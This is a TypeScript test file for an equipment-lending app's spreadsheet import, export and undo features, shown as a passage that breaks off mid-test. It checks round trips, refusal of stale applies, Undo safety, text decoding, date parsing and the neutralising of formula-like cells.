// Spreadsheets for every table: templates import cleanly, every export imports back as no changes (with random
// awkward data, seeded), a check writes nothing, row numbers are right, a stale Apply is refused, Undo puts back
// exactly what an import did. Runs on SQLite, and on Postgres when TEST_PG is set (fresh-db).
import { beforeEach, describe, expect, it } from 'vitest';
import { readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { DOCS, pageHead } from '../../scripts/docs-dir';
import { sql } from 'kysely';
import { all, get, openStore, run, type Store } from '../../src/lib/server/db';
import { applyCheck, applySheet, checkSheet, exportSheet, keepCheck, leftOut, undoSheet } from '../../src/lib/server/sheets';
import { getImport, undoImport } from '../../src/lib/server/catalog';
import { createBooking, scanOut } from '../../src/lib/server/custody';
import { setSetting } from '../../src/lib/server/settings';
import { csvCell, decodeSheet, readSheet, SHEET_KEYS, sheetLooksLike, specMarkdown, templateCsv, toCsv, uncell, type SheetKey } from '../../src/lib/sheets';
import { parseCsv } from '../../src/lib/csv';
import { verifyLedger } from '../../src/lib/server/custody';
import { freshWhere } from '../fresh-db';

let s: Store;
beforeEach(async () => {
	s = await openStore(await freshWhere('cc-sheets'));
});

const apply = async (k: SheetKey, text: string) => {
	const plan = await checkSheet(k, text, null, new Date(), s);
	const r = await applySheet(k, text, plan.print, null, new Date(), s);
	return { plan, r };
};
const counts = async () => {
	const out: Record<string, number> = {};
	for (const t of ['categories', 'models', 'kit_models', 'kits', 'items', 'borrowers', 'bookings', 'booking_lines', 'imports'])
		out[t] = (await get<{ n: number }>(sql`SELECT count(*) AS n FROM ${sql.table(t)}`, s))!.n;
	return out;
};
async function roundTrip() {
	for (const k of SHEET_KEYS) {
		const text = await exportSheet(k, s);
		const plan = await checkSheet(k, text, null, new Date(), s);
		expect(plan.problems, `${k} problems`).toEqual([]);
		expect({ k, added: plan.added, changed: plan.changed }).toEqual({ k, added: 0, changed: 0 });
	}
}

describe('sheets', () => {
	it('every template imports cleanly into an empty program, in order, and every export comes back as no changes', async () => {
		for (const k of SHEET_KEYS) {
			const { plan, r } = await apply(k, templateCsv(k));
			expect(plan.problems, k).toEqual([]);
			expect(r.ok, k).toBe(true);
			expect(plan.added, k).toBeGreaterThan(0);
		}
		// Four rows, one of them two tripods.
		expect((await counts()).items).toBe(5);
		expect((await counts()).bookings).toBe(2);
		await roundTrip();
		expect(await verifyLedger(s)).toEqual([]);
	});

	it('a check writes nothing, and the answer names rows by their number in the file', async () => {
		await apply('models', templateCsv('models'));
		const before = await counts();
		const bad = toCsv(['code', 'model', 'serial', 'status', 'kit', 'notes'], [
			['', 'Tripod', '', 'in_service', '', ''],
			['', '', '', '', '', ''],
			['', 'Tripod', '', 'broken', '', ''],
			['', 'Light stand', 'LS-1', '', '', ''],
			['', 'Light stand', 'LS-1', '', '', '']
		]);
		const plan = await checkSheet('items', bad, null, new Date(), s);
		expect(await counts()).toEqual(before);
		expect(plan.problems.map((p) => p.line)).toEqual([4, 6]);
		expect(plan.problems[0].message).toMatch(/^Status “broken” must be in service, maintenance, retired or lost\.$/);
		expect(plan.problems[1].message).toMatch(/already on row 5/);
		expect(plan.added).toBe(2);
		expect(plan.also).toEqual(['1 model (Light stand)']);
	});

	it('Apply refuses when the data changed since the check', async () => {
		const text = templateCsv('categories');
		const plan = await checkSheet('categories', text, null, new Date(), s);
		await run(sql`INSERT INTO categories (name) VALUES ('Audio')`, s);
		const r = await applySheet('categories', text, plan.print, null, new Date(), s);
		expect(r.ok).toBe(false);
		expect((await counts()).categories).toBe(1);
	});

	it('an empty cell leaves a value, a dash empties it, and Undo puts back exactly what it changed', async () => {
		await apply('models', templateCsv('models'));
		await apply('borrowers', templateCsv('borrowers'));
		const avery = (await get<{ id: number }>(sql`SELECT id FROM borrowers WHERE email = 'avery@example.org'`, s))!.id;
		const sheet = toCsv(['id', 'name', 'email', 'phone', 'group', 'notes'], [
			[String(avery), '', '', '555-0199', '-', 'Prefers mornings'],
			['', 'New Person', 'new@example.org', '', '', '']
		]).replace(",'-,", ',-,'); // a typed dash (toCsv writes a stored dash as text)
		const { plan, r } = await apply('borrowers', sheet);
		expect(plan.changed).toBe(1);
		expect(plan.added).toBe(1);
		expect(plan.rows[0].changes).toEqual(['phone (none) → 555-0199', 'group Intro to Video → (none)', 'notes']);
		expect(await get(sql`SELECT name, phone, group_name, notes FROM borrowers WHERE id = ${avery}`, s)).toEqual({ name: 'Avery Example', phone: '555-0199', group_name: '', notes: 'Prefers mornings' });
		// Someone changes the notes again by hand: Undo keeps that one and says so.
		await run(sql`UPDATE borrowers SET notes = 'Changed by hand' WHERE id = ${avery}`, s);
		const u = await undoSheet(r.ok ? r.id : 0, null, new Date(), s);
		expect(u).toMatchObject({ removed: 1, restored: 2, kept: 1 });
		expect(await get(sql`SELECT phone, group_name, notes FROM borrowers WHERE id = ${avery}`, s)).toEqual({ phone: '', group_name: 'Intro to Video', notes: 'Changed by hand' });
		expect(await get(sql`SELECT count(*) AS n FROM borrowers WHERE email = 'new@example.org'`, s)).toEqual({ n: 0 });
		expect(await undoSheet(r.ok ? r.id : 0, null, new Date(), s)).toEqual({ refused: 'It has been undone already.' });
	});

	it('bookings: never in as out, never past what is free, never changed by a sheet', async () => {
		for (const k of SHEET_KEYS.filter((k) => k !== 'bookings')) await apply(k, templateCsv(k));
		const day = (n: number) => new Date(Date.now() + n * 86_400_000).toISOString().slice(0, 10);
		const head = ['booking', 'borrower', 'pickup', 'return', 'status', 'note', 'model', 'kit_model', 'qty'];
		const plan = await checkSheet('bookings', toCsv(head, [
			['a', 'avery@example.org', `${day(3)} 10:00`, `${day(4)} 10:00`, 'out', '', 'Tripod', '', '1'],
			['b', 'avery@example.org', `${day(3)} 10:00`, `${day(4)} 10:00`, 'reserved', '', 'Tripod', '', '4'],
			['c', 'nobody@example.org', `${day(3)} 10:00`, `${day(4)} 10:00`, 'reserved', '', 'Tripod', '', '1'],
			['d', 'jordan@example.org', `${day(3)} 10:00`, `${day(4)} 10:00`, '', '', 'Tripod', '', '2'],
			['d', 'jordan@example.org', `${day(5)} 10:00`, `${day(6)} 10:00`, '', '', 'Field recorder', '', '1'],
			['e', 'jordan@example.org', `${day(3)} 10:00`, `${day(4)} 10:00`, '', '', 'Tripod', 'Camera kit', '1']
		]), null, new Date(), s);
		const said = plan.problems.map((p) => `${p.line}: ${p.message}`);
		expect(said[0]).toMatch(/^2: Booking a can’t come in as out: gear goes out by scanning/);
		expect(said[1]).toMatch(/^3: Booking b: only 3 Tripod are free then, and it asks for 4/);
		expect(said[2]).toMatch(/^4: No borrower here has the email nobody@example.org/);
		expect(said[3]).toMatch(/^6: This row of booking d differs from row 5: pickup .* return /);
		expect(said[4]).toMatch(/^7: Fill model or kit model on a row, not both/);
		expect(said).toHaveLength(5);
		expect(plan.added).toBe(0);
		// An exported booking edited in the sheet is refused, not changed.
		await apply('bookings', templateCsv('bookings'));
		const text = (await exportSheet('bookings', s)).replace('Weekend shoot', 'Moved shoot');
		const again = await checkSheet('bookings', text, null, new Date(), s);
		expect(again.problems[0].message).toMatch(/is here already and this sheet differs \(note\)/);
	});

	it('random awkward data exports and imports back as no changes (seeded)', async () => {
		let seed = 7;
		const r = () => ((seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff);
		const bits = ['-', "'=A1", "'-ish note", "'@home", "''x", 'Ångström', 'O’Neil', '"quoted"', 'a, b', 'semi; colon', '=SUM(A1)', '+1 lens', '@here', '-dash', 'tab\there', 'two\nlines', '  spaced  ', 'Ünïcödé', '日本語', 'x'];
		const word = () => r() < 0.15 ? bits[Math.floor(r() * 5)] : Array.from({ length: 1 + Math.floor(r() * 3) }, () => bits[Math.floor(r() * bits.length)]).join(' ').trim() || 'x';
		const now = new Date().toISOString();
		for (let i = 0; i < 25; i++) {
			const c = (await run(sql`INSERT INTO categories (name) VALUES (${'Cat ' + i + ' ' + word()})`, s)).lastInsertRowid;
			const m = (await run(sql`INSERT INTO models (name, category_id, description, created_at) VALUES (${'Model ' + i + ' ' + word()}, ${r() < 0.8 ? c : null}, ${r() < 0.5 ? word() : ''}, ${now})`, s)).lastInsertRowid;
			const km = (await run(sql`INSERT INTO kit_models (name, created_at) VALUES (${'Kit model ' + i + ' ' + word()}, ${now})`, s)).lastInsertRowid;
			const kit = (await run(sql`INSERT INTO kits (kit_model_id, code, name, status, created_at) VALUES (${km}, ${'K' + i}, ${word()}, ${['in_service', 'maintenance', 'retired'][i % 3]}, ${now})`, s)).lastInsertRowid;
			await run(sql`INSERT INTO items (model_id, code, serial, status, kit_id, notes, created_at) VALUES (${m}, ${'I' + i}, ${r() < 0.5 ? word() : ''}, 'in_service', ${r() < 0.5 ? kit : null}, ${r() < 0.5 ? word() : ''}, ${now})`, s);
			await run(sql`INSERT INTO borrowers (name, email, phone, group_name, notes, created_at) VALUES (${word()}, ${r() < 0.6 ? `p${i}@example.org` : ''}, ${r() < 0.3 ? '555-01' + i : ''}, ${r() < 0.5 ? word() : ''}, ${r() < 0.5 ? word() : ''}, ${now})`, s);
		}
		await roundTrip();
	});

	// The Borrowers template on the Items tab read people's names as models.
	it('a sheet checked on the wrong tab is named, and no template is taken for another on its own tab', () => {
		expect(sheetLooksLike('items', templateCsv('borrowers'))).toBe('borrowers');
		for (const k of SHEET_KEYS) expect(sheetLooksLike(k, templateCsv(k)), k).toBeNull();
	});

	it('cells that look like formulas are made inert, and come back as they were', () => {
		for (const v of ['=1+1', '+x', '@a', '-b', '-', '-3', "'=A1", "'-", "''", "'@home", "'plain", 'plain', 'a,b', 'say "hi"', ' pad ']) {
			const back = uncell(parseCsv(`h\n${csvCell(v)}\n`)[1][0]);
			expect(back).toBe(v);
		}
		expect(csvCell('=1+1')).toBe("'=1+1");
		expect(readSheet('categories', 'Category Name\nAudio\n').rows[0].cells).toEqual({ name: 'Audio' });
	});

	// An import that moved an item onto a model and kit it made itself.
	it('Undo puts back a moved item first, then takes off the model, kit and kit model the import made for it', async () => {
		for (const k of ['categories', 'models', 'kit_models', 'kits', 'items'] as const) await apply(k, templateCsv(k));
		const before = await counts();
		const code = (await get<{ code: string }>(sql`SELECT code FROM items ORDER BY id LIMIT 1`, s))!.code;
		const { plan, r } = await apply('items', toCsv(['code', 'model', 'kit'], [[code, 'Brand new model', 'Brand new kit 1']]));
		expect(plan.changed).toBe(1);
		expect(plan.also.sort()).toEqual(['1 kit (Brand new kit 1)', '1 kit model (Brand new kit)', '1 model (Brand new model)']);
		const u = await undoSheet(r.ok ? r.id : 0, null, new Date(), s);
		expect(u).toMatchObject({ removed: 3, restored: 2, kept: 0 });
		expect({ ...(await counts()), imports: 0 }).toEqual({ ...before, imports: 0 });
		const m = await apply('models', toCsv(['name', 'category'], [['Tripod', 'Grip and support']]));
		expect(await undoSheet(m.r.ok ? m.r.id : 0, null, new Date(), s)).toMatchObject({ removed: 1, restored: 1, kept: 0 });
		expect({ ...(await counts()), imports: 0 }).toEqual({ ...before, imports: 0 });
	});

	// A borrower the import added and staff then edited stays.
	it('Undo keeps an added borrower or item that someone changed since, and says so', async () => {
		const { r } = await apply('borrowers', toCsv(['name', 'email'], [['Kai Example', 'kai@example.org'], ['Lee Example', 'lee@example.org']]));
		await run(sql`UPDATE borrowers SET notes = 'Wrote this by hand' WHERE email = 'kai@example.org'`, s);
		expect(await undoSheet(r.ok ? r.id : 0, null, new Date(), s)).toMatchObject({ removed: 1, restored: 0, kept: 1 });
		expect(await get(sql`SELECT notes FROM borrowers WHERE email = 'kai@example.org'`, s)).toEqual({ notes: 'Wrote this by hand' });
		const it2 = await apply('items', toCsv(['model', 'serial'], [['Tripod', 'T-1'], ['Tripod', 'T-2']]));
		await run(sql`UPDATE items SET status = 'maintenance' WHERE serial = 'T-2'`, s);
		expect(await undoSheet(it2.r.ok ? it2.r.id : 0, null, new Date(), s)).toMatchObject({ removed: 1, restored: 0, kept: 2 });
	});

	// One check imports once, whatever happens to the post.
	it('a kept check imports once; the second Apply of it is refused and adds nothing', async () => {
		await apply('models', templateCsv('models'));
		const text = toCsv(['model'], [['Tripod'], ['Tripod']]);
		const c = await keepCheck('items', text, null, new Date(), s);
		expect(c.added).toBe(2);
		const first = await applyCheck(c.check, null, new Date(), s);
		expect(first.ok).toBe(true);
		const n = (await counts()).items;
		const second = await applyCheck(c.check, null, new Date(), s);
		expect(second).toMatchObject({ ok: false, why: 'used' });
		expect((await counts()).items).toBe(n);
		// Someone else's check, or a day-old one, isn't applied either.
		const other = await keepCheck('items', text, null, new Date(), s);
		expect(await applyCheck(other.check, 999, new Date(), s)).toMatchObject({ ok: false, why: 'gone' });
		expect(await applyCheck(other.check, null, new Date(Date.now() + 25 * 3_600_000), s)).toMatchObject({ ok: false, why: 'gone' });
		// The same file checked in two tabs, then applied in both: the second sees the import made
		// since its check and brings in nothing.
		const a = await keepCheck('items', text, null, new Date(), s);
		const b = await keepCheck('items', text, null, new Date(), s);
		await new Promise((ok) => setTimeout(ok, 5));
		expect((await applyCheck(a.check, null, new Date(), s)).ok).toBe(true);
		const after = (await counts()).items;
		expect(await applyCheck(b.check, null, new Date(), s)).toMatchObject({ ok: false, why: 'since' });
		expect((await counts()).items).toBe(after);
	});

	// A roster's First Name and Last Name make the name on the Borrowers sheet.
	it('First Name and Last Name are read as one name on the Borrowers sheet', () => {
		const r = readSheet('borrowers', 'First Name,Last Name,Email\nAda,Park,ada@example.org\n,Solo,solo@example.org\n', []);
		expect(r.problems).toEqual([]);
		expect(r.rows.map((x) => x.cells.name)).toEqual(['Ada Park', 'Solo']);
		expect(r.columns).toEqual({ read: ['email', 'First Name + Last Name as name'], ignored: [] });
		// A file with its own name column keeps it; the parts are then just other columns.
		expect(readSheet('borrowers', 'name,first name,last name\nAda P,Ada,Park\n', []).rows[0].cells.name).toBe('Ada P');
		// Only on Borrowers.
		expect(readSheet('models', 'first name,last name\nA,B\n', []).problems[0].message).toMatch(/needs “name”/);
	});

	// A column's own name beats a nickname, and a filled column beats an empty one.
	it('model beats name on Items, a filled heading beats an empty one, and company is a group', () => {
		const r = readSheet('items', 'name,model,serial\nA-cam,Camera body,SN1\n', []);
		expect(r.rows[0].cells.model).toBe('Camera body');
		expect(r.columns.ignored).toEqual(['name']);
		const snipe = readSheet('items', 'Asset Name,Model,Serial\n,Camera body,SN-0001\n', []);
		expect(snipe.rows[0].cells.model).toBe('Camera body');
		const mail = readSheet('borrowers', 'name,email,email address\nAda,,ada@example.org\n', []);
		expect(mail.rows[0].cells.email).toBe('ada@example.org');
		expect(readSheet('borrowers', 'name,company\nAda,Harbor Films\n', []).rows[0].cells.group).toBe('Harbor Films');
	});

	// A flat gear list's category goes to the models it adds, never to one already here.
	it('a category on Items goes to a new model only', async () => {
		await apply('models', 'name,category\nTripod,Grip\n');
		await apply('items', 'model,category,serial\nCamera body,Cameras,SN1\nTripod,Support,\n');
		const cats = await all<{ name: string; cat: string | null }>(sql`SELECT m.name, c.name AS cat FROM models m LEFT JOIN categories c ON c.id = m.category_id ORDER BY m.name`, s);
		expect(cats).toEqual([{ name: 'Camera body', cat: 'Cameras' }, { name: 'Tripod', cat: 'Grip' }]);
		await roundTrip();
	});

	// Bookings moved to another program find their person by name, never by a bare number.
	it('a bookings file moved to another program lands on the right person, or is refused', async () => {
		const now = Date.now();
		for (const n of ['Ana Ames', 'Ben Bell', 'Cy Cole', 'Dee Dunn']) await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES (${n}, '', ${new Date().toISOString()})`, s);
		await run(sql`DELETE FROM borrowers WHERE name = 'Ben Bell'`, s);
		await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Dee Dunn', '', ${new Date().toISOString()})`, s);
		const cy = (await get<{ id: number }>(sql`SELECT id FROM borrowers WHERE name = 'Cy Cole'`, s))!.id;
		const mk = async (who: number, note: string) => createBooking({ borrowerId: who, pickupAt: new Date(now + 2 * 86_400_000), returnAt: new Date(now + 3 * 86_400_000), note, lines: [], byScan: true, staffId: null } as never, s);
		await mk(cy, 'For Cy');
		const dees = await all<{ id: number }>(sql`SELECT id FROM borrowers WHERE name = 'Dee Dunn' ORDER BY id`, s);
		await mk(dees[1].id, 'For the second Dee');
		await apply('items', 'model,serial\nTripod,T1\nTripod,T2\n');
		const tri = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Tripod'`, s))!.id;
		await run(sql`INSERT INTO booking_lines (booking_id, model_id, qty) SELECT id, ${tri}, 1 FROM bookings`, s);
		const text = await exportSheet('bookings', s);
		expect(text).toContain(',Cy Cole,');
		expect(text).toContain(`#${dees[1].id} Dee Dunn`);
		// The same program: no changes.
		const same = await checkSheet('bookings', text, null, new Date(), s);
		expect(same.problems).toEqual([]);
		// Another program, numbered without the gap: Cy is found by name; "#5 Dee Dunn" points at someone else there.
		const other = await openStore(await freshWhere('cc-sheets-other'));
		for (const n of ['Ana Ames', 'Cy Cole', 'Dee Dunn', 'Eve Ennis', 'Fay Ford']) await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES (${n}, '', ${new Date().toISOString()})`, other);
		await applySheet('items', 'model,serial\nTripod,T1\n', (await checkSheet('items', 'model,serial\nTripod,T1\n', null, new Date(), other)).print, null, new Date(), other);
		const plan = await checkSheet('bookings', text, null, new Date(), other);
		expect(plan.added).toBe(1);
		expect(plan.problems.map((p) => p.message).join(' ')).toMatch(new RegExp(`Borrower #${dees[1].id} here is \\w+ \\w+, not Dee Dunn`));
		await applySheet('bookings', text, plan.print, null, new Date(), other);
		expect(await all(sql`SELECT w.name, b.note FROM bookings b JOIN borrowers w ON w.id = b.borrower_id`, other)).toEqual([{ name: 'Cy Cole', note: 'For Cy' }]);
	});

	// Exports that used to come back changed.
	it('a lone dash, a quote of our own, a twice-happening wall time and a big line all come back as no changes', async () => {
		await setSetting('time_zone', 'America/Los_Angeles', s);
		const now = new Date().toISOString();
		const m = (await run(sql`INSERT INTO models (name, created_at) VALUES ('Sandbag', ${now})`, s)).lastInsertRowid;
		await run(sql`INSERT INTO items (model_id, code, serial, status, notes, created_at) VALUES (${m}, 'I1', '-', 'in_service', ${"'-ish note"}, ${now})`, s);
		await run(sql`INSERT INTO items (model_id, code, serial, status, notes, created_at) VALUES (${m}, 'I2', ${"'=A1"}, 'in_service', '-', ${now})`, s);
		await run(sql`INSERT INTO kit_models (name, created_at) VALUES (${"'@home kit"}, ${now})`, s);
		await run(sql`INSERT INTO categories (name) VALUES ('-')`, s);
		const b = (await run(sql`INSERT INTO borrowers (name, email, phone, group_name, notes, created_at) VALUES ('-', 'dash@example.org', '-', '-', '', ${now})`, s)).lastInsertRowid;
		// The second 01:30 on the night the clocks go back, and a line bigger than a new booking may ask for.
		const bk = (await run(sql`INSERT INTO bookings (borrower_id, pickup_at, return_at, status, note, created_at) VALUES (${b}, '2027-11-07T09:30:00.000Z', '2027-11-08T17:00:00.000Z', 'returned', '', ${now})`, s)).lastInsertRowid;
		await run(sql`INSERT INTO booking_lines (booking_id, model_id, qty) VALUES (${bk}, ${m}, 250)`, s);
		if (s.dialect === 'sqlite') {
			await run(sql`INSERT INTO models (name, created_at) VALUES ('ÉCLAIR 16', ${now})`, s);
			await run(sql`INSERT INTO models (name, created_at) VALUES ('éclair 16', ${now})`, s);
		}
		expect((await exportSheet('bookings', s)).split('\r\n')[1]).toContain('2027-11-07T01:30-08:00');
		await roundTrip();
	});

	// Undo never puts a value back that a booking made since depends on.
	it('Undo keeps a status or a move that a booking made since needs, and says why', async () => {
		await apply('categories', templateCsv('categories'));
		await apply('models', toCsv(['name'], [['Judge gimbal'], ['Model A'], ['Model B']]));
		await apply('items', toCsv(['code', 'model', 'status'], [['JG1', 'Judge gimbal', 'maintenance'], ['X1', 'Model A', '']]));
		const second = await apply('items', toCsv(['code', 'model', 'status'], [['JG1', '', 'in_service'], ['X1', 'Model B', '']]));
		expect(second.plan.changed).toBe(2);
		const b = (await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Sam', 'sam@example.org', ${new Date().toISOString()})`, s)).lastInsertRowid;
		const gimbal = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Judge gimbal'`, s))!.id;
		const modelB = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Model B'`, s))!.id;
		const at = (d: number) => new Date(Date.now() + d * 86_400_000);
		expect((await createBooking({ borrowerId: b, pickupAt: at(3), returnAt: at(4), lines: [{ target: { modelId: gimbal }, qty: 1 }, { target: { modelId: modelB }, qty: 1 }], staffId: null }, s)).ok).toBe(true);
		const u = await undoSheet(second.r.ok ? second.r.id : 0, null, new Date(), s);
		// Nothing taken back is a refusal that says why, and the import isn't marked undone.
		expect((u as { refused: string }).refused).toMatch(/^Everything it added or changed is used or changed since.*(booking|need)/i);
		expect(await get(sql`SELECT undone_at FROM imports WHERE id = ${second.r.ok ? second.r.id : 0}`, s)).toEqual({ undone_at: null });
		expect(await get(sql`SELECT status FROM items WHERE code = 'JG1'`, s)).toEqual({ status: 'in_service' });
		expect(await get(sql`SELECT model_id FROM items WHERE code = 'X1'`, s)).toEqual({ model_id: modelB });
	});

	// Undoing the older import first, then the newer: the newer one's model is gone, so its move stays.
	it('undoing two imports oldest first answers in words, never an error', async () => {
		const a = await apply('items', toCsv(['code', 'model'], [['JX1', 'Judge model A']]));
		const b = await apply('items', toCsv(['code', 'model'], [['JX1', 'Judge model B']]));
		expect(await undoSheet(a.r.ok ? a.r.id : 0, null, new Date(), s)).toMatchObject({ kept: 1 });
		const u = await undoSheet(b.r.ok ? b.r.id : 0, null, new Date(), s);
		// The move and model B it still sits on stay: nothing taken back, so it says so with the reason.
		expect((u as { refused: string }).refused).toContain('The model it was on has been deleted since.');
	});

	// Shared emails come back as no changes; another program's ids never rename people here.
	it('two borrowers sharing an email export back as no changes; an id from another program is refused, not a rename', async () => {
		const now = new Date().toISOString();
		await run(sql`INSERT INTO borrowers (name, email, group_name, created_at) VALUES ('Riley Other', 'riley@example.org', 'Staff', ${now})`, s);
		await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Pat Shared One', 'family@example.org', ${now})`, s);
		await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Pat Shared Two', 'family@example.org', ${now})`, s);
		await roundTrip();
		const riley = (await get<{ id: number }>(sql`SELECT id FROM borrowers WHERE name = 'Riley Other'`, s))!.id;
		const plan = await checkSheet('borrowers', toCsv(['id', 'name', 'email'], [[String(riley), 'Avery Example', 'avery@example.org'], ['999', 'Jordan Sample', 'jordan@example.org']]), null, new Date(), s);
		expect(plan.problems.map((p) => p.message)).toEqual([`Id ${riley} here is Riley Other (riley@example.org), not Avery Example (avery@example.org). To add Avery Example, empty the id column; to rename Riley Other, keep their email on the row.`]);
		// An id nobody has here: matched by email, or added.
		expect(plan.added).toBe(1);
		// A rename by id that keeps the email is still a change.
		const ok = await checkSheet('borrowers', toCsv(['id', 'name', 'email'], [[String(riley), 'Riley Q. Other', 'riley@example.org']]), null, new Date(), s);
		expect(ok.changed).toBe(1);
		// No email on either side: a different name on an id is someone else too.
		const noMail = (await run(sql`INSERT INTO borrowers (name, group_name, created_at) VALUES ('Sky Nomail', 'Staff', ${now})`, s)).lastInsertRowid;
		const other = await checkSheet('borrowers', toCsv(['id', 'name', 'email', 'phone', 'group'], [[String(noMail), 'Avery Example', '', '', 'Intro to Video']]), null, new Date(), s);
		expect(other.problems.map((p) => p.message)).toEqual([`Id ${noMail} here is Sky Nomail, not Avery Example. To add Avery Example, empty the id column; to rename Sky Nomail, change the name on their page.`]);
		expect(other.changed).toBe(0);
	});

	// What other programs write.
	it('a Windows “CSV” from Excel, Excel’s dates, and a name split by a comma', () => {
		const bytes = new Uint8Array([...Buffer.from('name,email\r\nJos'), 0xe9, ...Buffer.from(' Pe'), 0xf1, ...Buffer.from('a,jose@example.org\r\n')]);
		expect(readSheet('borrowers', decodeSheet(bytes)).rows[0].cells.name).toBe('José Peña');
		// Windows-1252's own 0x80–0x9F: ’ “ ” – € …, which a plain decoder turns into control characters.
		expect(decodeSheet(new Uint8Array([0x4f, 0x92, 0x4e, 0x20, 0x93, 0x51, 0x94, 0x20, 0x96, 0x20, 0x80, 0x35, 0x85, 0xff]))).toBe('O’N “Q” – €5…ÿ');
		expect(readSheet('borrowers', 'name\nZo\u0019e\n').rows[0].cells.name).toBe('Zoe');
		const when = (v: string) => readSheet('bookings', `booking,borrower,pickup,return,model\n1,a@b.org,${v},2027-03-20 09:00,X\n`);
		expect(when('3/14/2027 9:30').rows[0].cells.pickup).toBe('3/14/2027 9:30');
		expect(when('14/03/2027 09:30').problems).toEqual([]);
		expect(when('2027-03-14 09:30 PM').problems).toEqual([]);
		expect(when('3/4/2027 9:30').problems[0].message).toMatch(/could be either month first or day first/);
		const split = readSheet('categories', 'name\nLights; grip\nAudio\n');
		expect(split.problems[0]).toMatchObject({ line: 2 });
		expect(split.problems[0].message).toMatch(/put a name that holds a comma or semicolon in quotes/);
	});

	// After Apply, the rows left out can be downloaded on their own, and the checked file is gone.
	it('Apply keeps only the rows it left out, and warns about rows nothing can recognise again', async () => {
		await apply('models', templateCsv('models'));
		const text = 'model,serial,status\r\nTripod,,\r\nTripod,,broken\r\n"Tripod, tall",T-9,\r\n';
		const c = await keepCheck('items', text, null, new Date(), s);
		expect(c.noKey).toBe(1);
		const r = await applyCheck(c.check, null, new Date(), s);
		expect(r.ok).toBe(true);
		expect(await leftOut(r.ok ? r.id : 0, s)).toEqual({ sheet: 'items', csv: 'model,serial,status\r\nTripod,,broken\r\n' });
		expect(await get(sql`SELECT body FROM sheet_checks WHERE id = ${c.check}`, s)).toEqual({ body: expect.stringMatching(/^imported:[0-9a-f]{64}:\d+$/) });
	});

	// The quick gear import's Undo never touches a sheet import.
	it('a booking left out goes into the left-out file whole, every row of it', async () => {
		await apply('categories', templateCsv('categories'));
		await apply('models', templateCsv('models'));
		await apply('borrowers', templateCsv('borrowers'));
		const text = toCsv(['booking', 'borrower', 'pickup', 'return', 'status', 'model', 'qty'], [
			['a', 'avery@example.org', '2026-01-05 10:00', '2026-01-06 10:00', 'returned', 'Tripod', '1'],
			['b', 'jordan@example.org', '2026-01-07 10:00', '2026-01-08 10:00', 'returned', 'Tripod', '2'],
			['b', 'nobody@example.org', '2026-01-07 10:00', '2026-01-08 10:00', 'returned', 'Field recorder', '1'],
			['b', 'jordan@example.org', '2026-01-07 10:00', '2026-01-08 10:00', 'returned', 'Mirrorless camera body', '1']
		]);
		const c = await keepCheck('bookings', text, null, new Date(), s);
		const r = await applyCheck(c.check, null, new Date(), s);
		expect(r.ok).toBe(true);
		const out = (await leftOut(r.ok ? r.id : 0, s))!.csv.trim().split('\r\n');
		expect(out.length).toBe(4);
		expect(out.slice(1).every((l) => l.startsWith('b,'))).toBe(true);
	});

	it('the same bookings file brought in twice is left out the second time, and says which booking it matches', async () => {
		for (const k of ['categories', 'kit_models', 'models', 'kits', 'items', 'borrowers', 'bookings'] as const) await apply(k, templateCsv(k));
		const n = (await counts()).bookings;
		const again = await apply('bookings', templateCsv('bookings'));
		expect(again.plan.added).toBe(0);
		expect(again.plan.problems.map((p) => p.message).join(' ')).toMatch(/Booking new-2 looks like booking \d+ here already/);
		expect((await counts()).bookings).toBe(n);
	});

	it('the quick import page’s Undo only knows its own imports', async () => {
		const { r } = await apply('items', toCsv(['model'], [['Tripod']]));
		const id = r.ok ? r.id : 0;
		expect(await getImport(id, s)).toBeUndefined();
		expect(await undoImport(id, null, s)).toBeNull();
		expect((await counts()).items).toBe(1);
	});

	it('Undo keeps an added model, category or booking someone changed since', async () => {
		const cats = await apply('categories', templateCsv('categories'));
		const mods = await apply('models', templateCsv('models'));
		await apply('borrowers', templateCsv('borrowers'));
		const books = await apply('bookings', templateCsv('bookings'));
		await run(sql`UPDATE models SET description = 'changed by hand' WHERE id = (SELECT min(id) FROM models)`, s);
		await run(sql`UPDATE bookings SET note = 'changed by hand' WHERE id = (SELECT min(id) FROM bookings)`, s);
		const ub = await undoSheet(books.r.ok ? books.r.id : 0, null, new Date(), s);
		expect((ub as { refused: string }).refused).toMatch(/Booking #\d+ is kept: it was changed since\./);
		expect((await counts()).bookings).toBe(1);
		const um = await undoSheet(mods.r.ok ? mods.r.id : 0, null, new Date(), s);
		expect((um as { kept: number }).kept).toBeGreaterThanOrEqual(1);
		expect((await all<{ n: string }>(sql`SELECT name AS n FROM models WHERE description = 'changed by hand'`, s)).length).toBe(1);
		await run(sql`UPDATE categories SET name = 'Renamed' WHERE id = (SELECT min(id) FROM categories)`, s);
		const uc = await undoSheet(cats.r.ok ? cats.r.id : 0, null, new Date(), s);
		expect((uc as { kept: number }).kept).toBeGreaterThanOrEqual(1);
		expect((await all<{ name: string }>(sql`SELECT name FROM categories WHERE name = 'Renamed'`, s)).length).toBe(1);
	});

	it('codes imported in lowercase or with a slash scan out as typed or as a scanner reads them', async () => {
		await apply('models', toCsv(['name'], [['Camera'], ['Tripod']]));
		await apply('items', toCsv(['code', 'model'], [['cam-01', 'Camera'], ['Tripod3', 'Tripod'], ['LIB/000123', 'Camera']]));
		const b = (await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Sam', 'sam@example.org', ${new Date().toISOString()})`, s)).lastInsertRowid;
		const cam = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Camera'`, s))!.id;
		const tri = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Tripod'`, s))!.id;
		const now = new Date();
		const r = await createBooking({ borrowerId: b, pickupAt: new Date(now.getTime() - 60_000), returnAt: new Date(now.getTime() + 86_400_000), lines: [{ target: { modelId: cam }, qty: 2 }, { target: { modelId: tri }, qty: 1 }], staffId: null }, s);
		expect(r.ok).toBe(true);
